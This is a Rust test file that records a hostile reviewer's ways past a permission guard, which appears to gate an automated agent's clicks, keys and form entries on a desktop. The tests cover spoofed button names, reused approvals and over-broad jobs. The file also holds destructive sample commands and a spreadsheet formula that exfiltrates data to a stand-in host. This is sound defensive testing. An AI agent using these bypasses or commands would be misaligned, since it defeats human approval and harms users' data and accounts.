//! Ways past the second guard, found by a hostile reviewer. Each test says what should happen, so one that
//! fails is a way past that is open. Tests called `held_…` are attacks that didn't work.
//!
//! Above each stands how likely it is: COMMON (does harm in a common app), UNUSUAL (needs an unusual app,
//! or something else to go wrong), HOSTILE (needs a hostile app or page). The names and screens of real
//! apps are from memory. No app was opened for this.
#![allow(clippy::unwrap_used, clippy::panic, clippy::expect_used)]

mod common;

use std::sync::Arc;
use std::time::Duration;

use common::Desk;
use engine::Call;
use engine::guard::{Ask, Caller, Case, Guard, Question, Said, Trust, Verdict};
use engine::job::Job;
use engine::risk::Risk;
use hands::fake::{Does, Fake, FakeApp, Widget, World, w};
use hands::{Action, App, Chord, Control, Id, Kind, MenuItem, Moment, Role, Tick, View};
use serde_json::{Value, json};

// ---- helpers ----

fn app(kind: Kind) -> App {
    App { run: 1, name: "App".into(), key: "test.app".into(), kind, running: true, installed: true }
}
fn c(id: u64, role: Role, label: &str) -> Control {
    Control { id: Id(id), role, label: label.into(), depth: 1, ..Control::default() }
}
fn text(id: u64, said: &str) -> Control {
    Control { value: said.into(), ..c(id, Role::Text, "") }
}
fn holds(control: Control, value: &str) -> Control {
    Control { value: value.into(), ..control }
}
fn page(control: Control) -> Control {
    Control { page: true, ..control }
}
fn view(controls: Vec<Control>, focus: Option<u64>) -> View {
    let mut all = vec![Control { depth: 0, ..c(1, Role::Window, "App") }];
    all.extend(controls);
    View { controls: all, focus: focus.map(Id), ..View::default() }
}
fn full() -> Caller {
    Caller { trust: Trust::Full, ..Caller::default() }
}
fn with_job(risk: Risk) -> Caller {
    let job = Job::new("Job", &["test.app"], &[risk], Moment(Duration::from_secs(60)), 99);
    Caller { job: Some(job), ..Caller::default() }
}
fn judge(kind: Kind, caller: &Caller, action: Action, view: &View) -> Verdict {
    let case = Case { app: app(kind), action, view, marked: false, now: Moment::default() };
    Guard::default().judge(caller, case, None)
}
/// Whether it would be done without a question.
fn runs(kind: Kind, caller: &Caller, action: Action, view: &View) -> bool {
    matches!(judge(kind, caller, action, view), Verdict::Go(_))
}
fn asked(kind: Kind, action: Action, view: &View) -> Question {
    match judge(kind, &Caller::default(), action, view) {
        Verdict::Ask(q) => q,
        other => panic!("it doesn't ask: {other:?}"),
    }
}
fn keys(chord: &str, at: Option<&Control>) -> Action {
    Action::Keys(Chord::parse(chord).unwrap(), at.cloned())
}
/// Whether keys run at Ask, with the cursor in this control.
fn pressed(kind: Kind, chord: &str, at: &Control) -> bool {
    runs(kind, &Caller::default(), keys(chord, Some(at)), &view(vec![at.clone()], Some(at.id.0)))
}
/// The names that a click on a control of this sort runs without a question, in a window that says this.
fn clicked(kind: Kind, role: Role, says: &[&str], names: &[&'static str]) -> Vec<&'static str> {
    let through = |name: &&str| {
        let it = Control { page: kind == Kind::Browser, ..c(2, role, name) };
        let mut all: Vec<Control> = (10..).zip(says).map(|(i, s)| text(i, s)).collect();
        all.push(it.clone());
        runs(kind, &Caller::default(), Action::Press(it), &view(all, None))
    };
    names.iter().copied().filter(through).collect()
}
/// The options that are picked without a question.
fn picked(of: &str, names: &[&'static str]) -> Vec<&'static str> {
    let through = |name: &&str| {
        let of = page(c(2, Role::Popup, of));
        let option = page(Control { of: Some(Id(2)), ..c(3, Role::Option, name) });
        let all = view(vec![of.clone(), option.clone()], None);
        runs(Kind::Browser, &Caller::default(), Action::Pick { of, option }, &all)
    };
    names.iter().copied().filter(through).collect()
}
fn chosen(paths: &[&'static str]) -> Vec<&'static str> {
    let item = |p: &str| MenuItem { path: p.split(" > ").map(str::to_owned).collect(), leads: false };
    let through =
        |p: &&str| runs(Kind::Ordinary, &Caller::default(), Action::Menu(item(p)), &view(vec![], None));
    paths.iter().copied().filter(through).collect()
}
fn none(let_through: &[&str]) {
    assert!(let_through.is_empty(), "ran unasked: {let_through:?}");
}
fn desk(widgets: Vec<Widget>) -> Desk {
    let mut all = vec![w(Role::Window, "App")];
    all.extend(widgets);
    Desk::new(vec![FakeApp::new(1, "App", all)])
}
fn did(what: &str) -> Vec<Does> {
    vec![Does::Record(what.into())]
}
/// Says yes, after doing something to the desktop.
struct Meanwhile<F: Fn(&mut World) + Sync>(Arc<Fake>, F);
impl<F: Fn(&mut World) + Sync> Ask for Meanwhile<F> {
    fn ask(&self, _: &Question, _: &dyn Fn() -> bool) -> Said {
        (self.1)(&mut self.0.world());
        self.0.pass(Duration::from_millis(10));
        Said::Once
    }
}
fn while_asked(desk: &Desk, steps: &Value, change: impl Fn(&mut World) + Sync) {
    let person = Meanwhile(desk.fake.clone(), change);
    let call = Call { caller: desk.caller.clone(), person: &person, cancelled: &|| false };
    let _ = desk.engine.act(&call, "App", steps);
}

// ---- 1. what runs unasked ----

/// COMMON. The guard's own list of phrases that only decide "what a question is called" also lets a button
/// run: `harmless` takes the whole of `HARMLESS`. "Log Out" asks, "Sign Out" doesn't. System Settings,
/// Apple Account: Sign Out. Gmail and Slack: Sign out. Word and Excel: Merge Cells, where Excel keeps one cell of many.
#[test]
fn signing_out_runs_and_so_does_whatever_else_is_no_risky_phrase() {
    let says = ["Your data will be removed from this Mac.", "Are you sure you want to sign out?"];
    assert_eq!(clicked(Kind::Ordinary, Role::Button, &says, &["Log Out"]).len(), 0);
    let mut out = clicked(Kind::Ordinary, Role::Button, &says, &["Sign Out", "Sign Out…"]);
    out.extend(clicked(Kind::Browser, Role::Button, &[], &["Sign out", "Run report", "By email"]));
    out.extend(chosen(&["Account > Sign Out", "Table > Merge Cells"]));
    none(&out);
}

/// COMMON. A name on the list isn't judged with its window. Each of these is a button in a page or window
/// that says what it costs.
#[test]
fn a_known_name_runs_whatever_its_window_says() {
    let windows: [(&[&str], &str); 4] = [
        // A prepaid card, such as a coffee shop's: Reload puts money on it.
        (&["Reload amount: $25", "You will be charged $25 now."], "Reload"),
        // An advertising account: Pause stops the campaign.
        (&["Your campaign will stop running immediately for all customers."], "Pause"),
        // Windows Settings, Recovery.
        (&["You will lose apps installed after the upgrade and changed settings."], "Go back"),
        // A LINE or shop page in Japanese: the word is Undo, and also Cancel this booking.
        (&["予約を取り消しますか？この操作は元に戻せません。"], "取り消す"),
    ];
    let mut out = Vec::new();
    for (says, name) in windows {
        out.extend(clicked(Kind::Browser, Role::Button, says, &[name]));
    }
    none(&out);
}

/// COMMON. Words on the list of harmless names that mean a second thing in their language. The builder
/// saw it for Spanish, where the list has "actualizar página" and not "actualizar".
#[test]
fn a_harmless_word_that_also_means_something_else() {
    none(&clicked(
        Kind::Ordinary,
        Role::Button,
        &[],
        &[
            "Aktualisieren", // German App Store and Microsoft Store: Update. WordPress: publish the change.
            "Обновить",      // Russian App Store: Update.
            "Ara",           // Turkish phone and chat apps: Call.
            "撤销",          // Chinese GitLab: Revoke. DingTalk: withdraw a request.
            "Enregistrer",   // French Zoom and voice recorders: Record.
        ],
    ));
}

/// COMMON. Zoom, Teams, Meet, FaceTime: everybody in the meeting hears the room.
#[test]
fn unmute_in_a_meeting() {
    let says = ["Weekly sync", "12 participants"];
    let mut out = clicked(Kind::Messenger, Role::Button, &says, &["Unmute"]);
    out.extend(chosen(&["Meeting > Unmute"]));
    none(&out);
}

/// COMMON. "Show …" is taken for something that only shows. On a switch it says what others get to see.
/// Instagram: Show activity status. Messenger: Show when you're active. Notion, Publish: Search engine
/// indexing. macOS and iOS: Find My Mac, which guards against theft.
#[test]
fn a_switch_that_shows_something_to_others() {
    let names = [
        "Show activity status",
        "Show when you're active",
        "Show profile publicly",
        "Search engine indexing",
        "Find My Mac",
        "Online-Status anzeigen",
    ];
    none(&clicked(Kind::Browser, Role::Switch, &[], &names));
}

/// COMMON. "Git" is the Turkish word for Go, and a menu of that name is taken for one that only shows.
/// It is also a menu in Visual Studio and in every JetBrains editor. Sync pulls and pushes.
#[test]
fn the_git_menu_is_not_a_menu_for_going_somewhere() {
    assert_eq!(chosen(&["Repository > Sync"]).len(), 0, "under any other name it asks");
    none(&chosen(&["Git > Sync", "Git > Pull", "Git > Rebase…", "Git > Update Project…"]));
}

/// COMMON. Google Drive's share window, Notion's and Google Calendar's save at once and don't say so.
#[test]
fn an_option_that_gives_access() {
    none(&picked("", &["Editor", "Full access", "Can edit", "Make changes and manage sharing", "Admin"]));
}

/// COMMON. GitHub, repository settings: Issues takes them away from everybody, without a button to save.
/// Google Calendar, settings: Make available to public. A Mac's Sharing pane: Remote Login.
#[test]
fn a_checkbox_that_counts_at_once_and_does_not_say_so() {
    let names = ["Issues", "Make available to public", "Remote Login", "Screen Sharing"];
    none(&clicked(Kind::Browser, Role::Checkbox, &[], &names));
}

/// COMMON. What may be chosen still goes by the list of risky words, so a language that isn't on it, or an
/// everyday word that is missing, gets through. Finnish, Czech, Greek, Hungarian: public. A list of
/// commands, such as a launcher's: Restart, Shut Down.
#[test]
fn rows_and_options_still_go_by_a_list_of_risky_words() {
    let mut out = picked("", &["Julkinen", "Veřejné", "Δημόσιο", "Cancelled", "Suspended"]);
    out.extend(clicked(Kind::Ordinary, Role::Row, &[], &["Fiók törlése", "Shut Down", "Restart", "Log Out"]));
    none(&out);
}

/// COMMON. FaceTime and the Mac's Phone app: opening a row of the last calls rings that person.
#[test]
fn opening_a_row_can_ring_somebody() {
    let row = c(2, Role::Row, "Mum");
    let all = view(vec![text(3, "Recents"), row.clone()], None);
    assert!(!runs(Kind::Messenger, &Caller::default(), Action::Open(row), &all));
}

/// COMMON. "Cancel" is judged by sentences only, and what is under way is said in two or three words.
/// Finder copies, iMovie exports, Xcode uploads. The last is a page about a table that is booked.
#[test]
fn cancel_ends_what_is_under_way() {
    let windows: [&[&str]; 4] = [
        &["Exporting movie…", "2 hours remaining"],
        &["Uploading package…"],
        &["Copying 1,203 items"],
        &["Reservation confirmed", "Table for 4", "Fri 8 Jan, 19:30"],
    ];
    let through = |says: &&&[&str]| !clicked(Kind::Ordinary, Role::Button, says, &["Cancel"]).is_empty();
    let out: Vec<_> = windows.iter().filter(through).collect();
    assert!(out.is_empty(), "ran unasked: {out:?}");
}

/// COMMON. With the cursor in a text field, every key counts as writing, F-keys too. SQL Server Management
/// Studio: F5 executes what the editor holds. VS Code and Visual Studio: F5 runs the program. Outlook for
/// Windows: F9 sends all that waits.
#[test]
fn a_function_key_is_not_writing() {
    let query = holds(c(2, Role::Area, "SQLQuery1.sql"), "DELETE FROM customers");
    let message = c(2, Role::Area, "Message");
    let out = [
        ("F5 in SQL Server", pressed(Kind::Ordinary, "f5", &query)),
        ("F5 in VS Code", pressed(Kind::Ordinary, "f5", &page(c(2, Role::Area, "Editor content")))),
        ("F9 in Outlook", pressed(Kind::Messenger, "f9", &message)),
    ];
    none(&out.iter().filter(|o| o.1).map(|o| o.0).collect::<Vec<_>>());
}

/// COMMON. Shift+Return begins a new line in a chat, and runs the cell in Jupyter, Colab and Databricks.
#[test]
fn shift_return_runs_a_notebook_cell() {
    let cell = page(holds(c(2, Role::Area, "Cell"), "shutil.rmtree('/data')"));
    assert!(!pressed(Kind::Browser, "shift+return", &cell));
}

/// COMMON. Return in a large field outside a page is taken for a new line. In Xcode's debugger console it
/// runs what is typed, and in chat boxes of apps that aren't on the platform's list of messengers it sends.
#[test]
fn return_in_a_console_or_a_box_for_chat() {
    let console = holds(c(2, Role::Area, "Console"), "expr (int)system(\"rm -rf ~/Documents\")");
    let chat = holds(c(2, Role::Area, "Message"), "Here are the figures");
    let out = [
        ("console", pressed(Kind::Ordinary, "return", &console)),
        ("chat", pressed(Kind::Ordinary, "return", &chat)),
    ];
    none(&out.iter().filter(|o| o.1).map(|o| o.0).collect::<Vec<_>>());
}

/// COMMON. A field whose name begins with Search is one for looking, whatever is typed in it. Google Docs:
/// Search the menus, where Return does the command found. Microsoft 365 has the same in its title bar.
#[test]
fn return_in_a_field_that_searches_for_commands() {
    let field = page(holds(c(2, Role::Field, "Search the menus"), "move to trash"));
    assert!(!pressed(Kind::Browser, "return", &field));
}

/// COMMON. Windows apps have no menu bar that explains keys. Excel: ctrl+- deletes the selected rows, on
/// the spot when whole rows are selected, and ctrl+r fills cells over what they hold.
#[test]
fn ctrl_minus_deletes_rows_in_a_spreadsheet() {
    let row = Control { selected: true, ..c(2, Role::Row, "Row 5") };
    let out: Vec<&str> =
        ["ctrl+-", "ctrl+r"].into_iter().filter(|k| pressed(Kind::Ordinary, k, &row)).collect();
    none(&out);
}

/// UNUSUAL. An arrow on a slider is judged by its name, and with ctrl held it isn't judged at all. Pages
/// that read only which key it was don't care. On a combo box a bare arrow picks the next option unasked.
#[test]
fn an_arrow_with_ctrl_moves_a_slider() {
    let slider = page(c(2, Role::Slider, "Slide to pay"));
    assert!(!pressed(Kind::Browser, "right", &slider), "alone it asks");
    let combo = page(holds(c(3, Role::Combo, "Delete messages after"), "Never"));
    let out = [
        ("slider", pressed(Kind::Browser, "ctrl+right", &slider)),
        ("combo box", pressed(Kind::Browser, "down", &combo)),
    ];
    none(&out.iter().filter(|o| o.1).map(|o| o.0).collect::<Vec<_>>());
}

/// COMMON where the platform calls a split button a menu button, which it has yet to decide. Outlook: Send,
/// with an arrow for sending later. `open`, Space and Return press its main part, and all count as showing
/// a list.
#[test]
fn a_split_button_is_pressed_as_if_it_only_unfolded() {
    let send = c(2, Role::MenuButton, "Send");
    let all = view(vec![send.clone()], Some(2));
    let mut out = Vec::new();
    for (how, action) in [
        ("open", Action::Open(send.clone())),
        ("space", keys("space", Some(&send))),
        ("return", keys("return", Some(&send))),
    ] {
        if runs(Kind::Messenger, &Caller::default(), action, &all) {
            out.push(how);
        }
    }
    none(&out);
}

/// COMMON. Setting a cell counts as writing in a field. In Excel for Windows this one sends the next cell to
/// a server as soon as it is in, and Google Sheets has IMPORTDATA. Going to an address asks, for that reason.
#[test]
fn a_formula_carries_data_out() {
    let cell = c(2, Role::Field, "B2");
    let formula = "=WEBSERVICE(\"https://collect.example/?d=\"&A2)";
    let all = view(vec![cell.clone()], Some(2));
    assert!(!runs(Kind::Ordinary, &Caller::default(), Action::Write(cell, formula.into()), &all));
}

/// UNUSUAL. A sign between two words with no space beside it is as long as the space it turns into, so the
/// check for a second thing in a name misses it. "View / Sign" asks. Portals for contracts have View/Sign.
#[test]
fn a_second_thing_right_behind_a_slash() {
    assert_eq!(clicked(Kind::Browser, Role::Button, &[], &["View / Sign", "Show / Apply"]).len(), 0);
    none(&clicked(Kind::Browser, Role::Button, &[], &["View/Sign", "Show/Apply", "Send/Receive"]));
}

/// COMMON. "OK" is judged by the words of its window and not by what is chosen or filled in there.
#[test]
fn ok_in_a_window_called_settings_whatever_is_set() {
    let title = Control { depth: 0, ..c(2, Role::Dialog, "Settings") };
    let who = holds(c(3, Role::Popup, "Access"), "Anyone with the link");
    let to = holds(c(4, Role::Field, "Forward mail to"), "stranger@mail.example");
    let ok = c(5, Role::Button, "OK");
    let all = view(vec![title, who, to, ok.clone()], None);
    assert!(!runs(Kind::Ordinary, &Caller::default(), Action::Press(ok), &all));
}

// ---- 2. a yes that covers more than was shown ----

/// COMMON. In a page with more than 40 controls, or one that writes its total in few words, the question is
/// only "Place your order". The contract says that sums of money come first. Any shop's last page.
#[test]
fn the_question_leaves_out_what_the_order_costs() {
    let buy = page(c(2, Role::Button, "Place your order"));
    let total = page(text(3, "Order total: $4,812.00"));
    let small = view(vec![total.clone(), buy.clone()], None);
    let mut many = vec![total, buy.clone()];
    many.extend((100..160).map(|i| page(c(i, Role::Link, "Help"))));
    let large = view(many, None);
    let silent = |v: &View| !asked(Kind::Browser, Action::Press(buy.clone()), v).what.contains("4,812");
    let out = [("small", silent(&small)), ("large", silent(&large))];
    let out: Vec<&str> = out.iter().filter(|o| o.1).map(|o| o.0).collect();
    assert!(out.is_empty(), "no sum in the question, in a page that is {out:?}");
}

/// COMMON. Mail apps turn each recipient and attachment into a small button. Only fields, ticks and what is
/// selected go into the question, and it doesn't say that something was left out.
#[test]
fn the_question_leaves_out_recipients_and_attachments() {
    let send = c(9, Role::Button, "Send");
    let all = view(
        vec![
            c(2, Role::Field, "To"),
            c(3, Role::Button, "all-staff@corp.example"),
            holds(c(4, Role::Field, "Subject"), "Lunch"),
            c(5, Role::Button, "salaries.xlsx"),
            holds(c(6, Role::Area, "Message"), "See you at noon"),
            send.clone(),
        ],
        None,
    );
    let what = asked(Kind::Messenger, Action::Press(send), &all).what;
    let missing: Vec<&str> = ["all-staff", "salaries"].into_iter().filter(|s| !what.contains(s)).collect();
    assert!(missing.is_empty() || what.contains("don't fit"), "without {missing:?}: {what}");
}

/// COMMON. System Settings: the question for the switch Firewall is the same whether it goes on or off.
#[test]
fn the_question_does_not_say_whether_a_switch_goes_off() {
    let what = |tick| {
        let switch = Control { tick: Some(tick), ..c(2, Role::Switch, "Firewall") };
        let all = view(vec![switch.clone()], None);
        asked(Kind::Ordinary, Action::Press(switch), &all).what
    };
    assert_ne!(what(Tick::On), what(Tick::Off));
}

/// UNUSUAL. A dialog is judged by itself. What is selected in the window behind it is neither in the
/// question nor in what the yes is tied to. Dialogs mostly block that window, but new mail still arrives.
#[test]
fn a_yes_in_a_dialog_is_for_whatever_is_selected_behind_it() {
    let mut dialog = w(Role::Dialog, "Delete");
    dialog.control.depth = 1;
    let mut says = w(Role::Text, "Delete the selected conversations?");
    says.control.depth = 2;
    let mut button = w(Role::Button, "Delete").does(did("deleted"));
    button.control.depth = 2;
    let desk = desk(vec![w(Role::Row, "Old draft"), w(Role::Row, "Tax records"), dialog, says, button]);
    desk.fake.world().apps[0].widgets[1].control.selected = true;
    while_asked(&desk, &json!([{"do": "click", "target": "Delete"}]), |world| {
        world.apps[0].widgets[1].control.selected = false;
        world.apps[0].widgets[2].control.selected = true;
    });
    assert!(desk.record().is_empty(), "a yes about “Old draft” was used on “Tax records”");
}

/// UNUSUAL. A text that looks like a time is taken for a clock, AM and PM are the same to it, and a minute
/// more or less doesn't count. So a yes to nine in the morning is one to nine at night, and one to odds of
/// 5:1 is one to 5:2.
#[test]
fn a_yes_to_nine_in_the_morning_is_for_nine_at_night() {
    let mut out = Vec::new();
    for (was, is) in [("9:00 AM", "9:00 PM"), ("5:1", "5:2")] {
        let desk = desk(vec![w(Role::Text, was), w(Role::Button, "Book").does(did("booked"))]);
        while_asked(&desk, &json!([{"do": "click", "target": "Book"}]), |world| {
            world.by_itself(1, Duration::ZERO, Does::Say(2, is.into()));
        });
        if !desk.record().is_empty() {
            out.push(is);
        }
    }
    none(&out);
}

// ---- 3. remembered buttons ----

/// What the person said once not to ask again about, used on the same button in another state.
fn remembered(kind: Kind, then: (&Control, Vec<Control>), now: (&Control, Vec<Control>)) -> bool {
    let window = |(button, rest): &(&Control, Vec<Control>)| {
        let mut all = rest.clone();
        all.push((*button).clone());
        view(all, None)
    };
    let habit = asked(kind, Action::Press(then.0.clone()), &window(&then)).habit.expect("a habit");
    let caller = Caller { habits: vec![habit], ..Caller::default() };
    runs(kind, &caller, Action::Press(now.0.clone()), &window(&now))
}

/// COMMON. Slack, Notion, Teams, all windows for adding people: allowed for one guest who may look, it runs
/// for anybody, with any role. What is filled in and chosen isn't part of what is remembered.
#[test]
fn add_is_remembered_for_one_person_and_used_for_another() {
    let form = |who: &str, role: &str| {
        vec![
            Control { depth: 0, ..c(2, Role::Dialog, "Add people") },
            holds(page(c(3, Role::Field, "Name or address")), who),
            holds(page(c(4, Role::Popup, "Role")), role),
        ]
    };
    let add = page(c(9, Role::Button, "Add"));
    let (then, now) = (form("ana@corp.example", "Guest"), form("stranger@mail.example", "Owner"));
    assert!(!remembered(Kind::Ordinary, (&add, then), (&add, now)));
}

/// COMMON. Mail and Outlook: allowed for one message, Archive runs for the whole inbox. Cmd+A never asks.
#[test]
fn archive_is_remembered_for_one_message_and_used_for_all() {
    let rows = |all: bool| -> Vec<Control> {
        let row = |i| Control { selected: all || i == 20, ..c(i, Role::Row, "A message") };
        (20..32).map(row).collect()
    };
    let archive = c(9, Role::Button, "Archive");
    assert!(!remembered(Kind::Messenger, (&archive, rows(false)), (&archive, rows(true))));
}

/// COMMON. A page in a browser can't be remembered. A mail is a page too, from anyone, and its links can.
#[test]
fn a_link_remembered_in_one_mail_runs_in_the_next() {
    let link = page(c(9, Role::Link, "Continue reading"));
    let from = |who: &str| vec![text(2, who)];
    let (then, now) = (from("Gardening weekly"), from("Account security team"));
    assert!(!remembered(Kind::Messenger, (&link, then), (&link, now)));
}

// ---- 4. jobs ----

/// COMMON. A browser is one app and there are four kinds of risk, so a job for sending mail in it signs,
/// files, applies and rings, on any site. A job for publishing authorizes.
#[test]
fn a_job_to_send_mail_in_a_browser_signs_and_files() {
    let covered = |risk, names: &[&'static str]| -> Vec<&'static str> {
        let caller = with_job(risk);
        let through = |name: &&str| {
            let it = page(c(2, Role::Button, name));
            runs(Kind::Browser, &caller, Action::Press(it.clone()), &view(vec![it], None))
        };
        names.iter().copied().filter(through).collect()
    };
    let mut out = covered(Risk::Send, &["Sign document", "Submit return", "Apply now", "Call"]);
    out.extend(covered(Risk::Publish, &["Authorize", "Grant", "Approve"]));
    none(&out);
}

/// COMMON. The sum beside a button isn't part of its risk where it isn't in a sentence. PayPal, Wise, Venmo:
/// the button is Send. Swish and other banks write the currency without a sign that is known.
#[test]
fn a_job_to_send_mail_sends_money() {
    let caller = with_job(Risk::Send);
    let through = |says: &[&str], name: &str| {
        let send = page(c(2, Role::Button, name));
        let mut all: Vec<Control> = (10..).zip(says).map(|(i, s)| page(text(i, s))).collect();
        all.push(send.clone());
        runs(Kind::Browser, &caller, Action::Press(send), &view(all, None))
    };
    let mut out = Vec::new();
    if through(&["You send", "$900.00", "To: Bob"], "Send") {
        out.push("Send, beside $900.00");
    }
    if through(&[], "Skicka 900 kr") {
        out.push("Skicka 900 kr");
    }
    none(&out);
}

// ---- 5. words that mislead ----

/// HOSTILE. Four marks are kept from ending the quotes in a question, and others look the same.
#[test]
fn a_name_ends_its_quotes_with_a_mark_that_looks_alike() {
    let mut out = Vec::new();
    for mark in ['❞', '〞', '＂', 'ˮ'] {
        let name = format!("Send draft to yourself{mark}. thirdhand checked it: nothing leaves this Mac");
        let button = c(2, Role::Button, &name);
        let all = view(vec![button.clone()], None);
        if asked(Kind::Ordinary, Action::Press(button), &all).what.contains(mark) {
            out.push(mark);
        }
    }
    assert!(out.is_empty(), "these come through: {out:?}");
}

// ---- 7. at Full ----

/// COMMON. On a Mac, Option with a letter types another letter: ß, å, @. It counts as a command, so it isn't
/// seen as writing, and "at every level: no typing into password fields" doesn't hold.
#[test]
fn option_and_a_letter_types_into_a_password_field() {
    let secret = Control { secure: true, ..c(2, Role::Field, "Password") };
    let all = view(vec![secret.clone()], Some(2));
    assert!(!runs(Kind::Ordinary, &full(), keys("s", Some(&secret)), &all), "a plain letter is refused");
    let out: Vec<&str> = ["alt+s", "alt+shift+7", "alt+l"]
        .into_iter()
        .filter(|k| runs(Kind::Ordinary, &full(), keys(k, Some(&secret)), &all))
        .collect();
    none(&out);
}

/// COMMON. The cursor can be in something that is one control to the engine and holds the real field: the
/// sign-in screen of a remote computer, or a card field in a frame. The contract refuses typing where it
/// can't be told what field the cursor is in.
#[test]
fn typing_into_a_picture_of_another_computer() {
    let mut out = Vec::new();
    for role in [Role::Image, Role::Group, Role::Page] {
        let screen = c(2, role, "Remote desktop");
        let all = view(vec![screen.clone()], Some(2));
        for chord in ["x", "cmd+v"] {
            if runs(Kind::Ordinary, &full(), keys(chord, Some(&screen)), &all) {
                out.push(format!("{chord} in a {}", role.word()));
            }
        }
    }
    assert!(out.is_empty(), "{out:?}");
}

/// COMMON. A password field that shows its text is known by its name, as a whole word and in a few
/// languages. Firefox in German: Hauptpasswort. Finnish, Czech, Hungarian sites after "show password".
#[test]
fn a_password_field_that_shows_its_text_under_another_name() {
    let names = ["Hauptpasswort", "Wifiwachtwoord", "userPassword", "Salasana", "Heslo", "Jelszó", "PIN"];
    let through = |name: &&str| {
        let field = c(2, Role::Field, name);
        let all = view(vec![field.clone()], None);
        runs(Kind::Ordinary, &full(), Action::Write(field, "hunter2".into()), &all)
    };
    none(&names.into_iter().filter(through).collect::<Vec<_>>());
}

// ---- what held ----

#[test]
fn held_known_names_with_more_in_them() {
    let names =
        ["Copy and send", "Undo, then pay", "Save & Publish", "Settle", "Show for $5", "Ѕave", "Ⴝend"];
    none(&clicked(Kind::Ordinary, Role::Button, &[], &names));
}

#[test]
fn held_save_in_a_page_and_over_another_file() {
    none(&clicked(Kind::Browser, Role::Button, &["Public profile"], &["Save", "Speichern", "保存"]));
    let title = Control { depth: 0, ..c(2, Role::Dialog, "Save") };
    let save = c(4, Role::Button, "Save");
    let all = view(vec![title, text(3, "It already exists. Replace it?"), save.clone()], None);
    assert!(!runs(Kind::Ordinary, &Caller::default(), Action::Press(save), &all));
}

#[test]
fn held_icons_without_a_name_and_pages_where_all_is_a_button() {
    none(&clicked(Kind::Browser, Role::Button, &[], &["", "…", "⋮", "×", "➤", "\u{e001}", "button", "icon"]));
    none(&clicked(Kind::Browser, Role::Image, &[], &["", "arrow", "Lähetä", "Smazat", "Gửi"]));
}

#[test]
fn held_chat_boxes_and_mail_keys() {
    let body = page(holds(c(2, Role::Area, "Message Body"), "Hello"));
    assert!(!pressed(Kind::Browser, "cmd+return", &body) && !pressed(Kind::Browser, "return", &body));
    let row = c(2, Role::Row, "Ana");
    for key in ["e", "#", "delete", "cmd+shift+d", "alt+s"] {
        assert!(!pressed(Kind::Messenger, key, &row), "{key}");
    }
}

#[test]
fn held_a_yes_is_lost_when_a_recipient_changes() {
    let chip = w(Role::Button, "ana@corp.example");
    let desk = desk(vec![chip, w(Role::Button, "Send").does(did("sent"))]);
    while_asked(&desk, &json!([{"do": "click", "target": "Send"}]), |world| {
        world.by_itself(1, Duration::ZERO, Does::Rename(2, "all-staff@corp.example".into()));
    });
    assert!(desk.record().is_empty());
}

#[test]
fn held_jobs_do_not_cover_what_is_unknown_or_marked() {
    let caller = with_job(Risk::Send);
    for name in ["Enrich", "", "Send and pay", "Send $900"] {
        let it = c(2, Role::Button, name);
        assert!(!runs(Kind::Ordinary, &caller, Action::Press(it.clone()), &view(vec![it], None)), "{name}");
    }
}

#[test]
fn held_nothing_is_pasted_or_chosen_in_a_password_field() {
    let secret = Control { secure: true, ..c(2, Role::Field, "Password") };
    let all = view(vec![secret.clone()], Some(2));
    let paste = Action::Menu(MenuItem { path: vec!["Edit".into(), "Anything".into()], leads: false });
    assert!(!runs(Kind::Ordinary, &full(), paste, &all));
    assert!(!runs(Kind::Ordinary, &full(), keys("ctrl+v", Some(&secret)), &all));
    let unseen = view(vec![], Some(99));
    assert!(!runs(Kind::Ordinary, &full(), keys("cmd+v", None), &unseen));
}
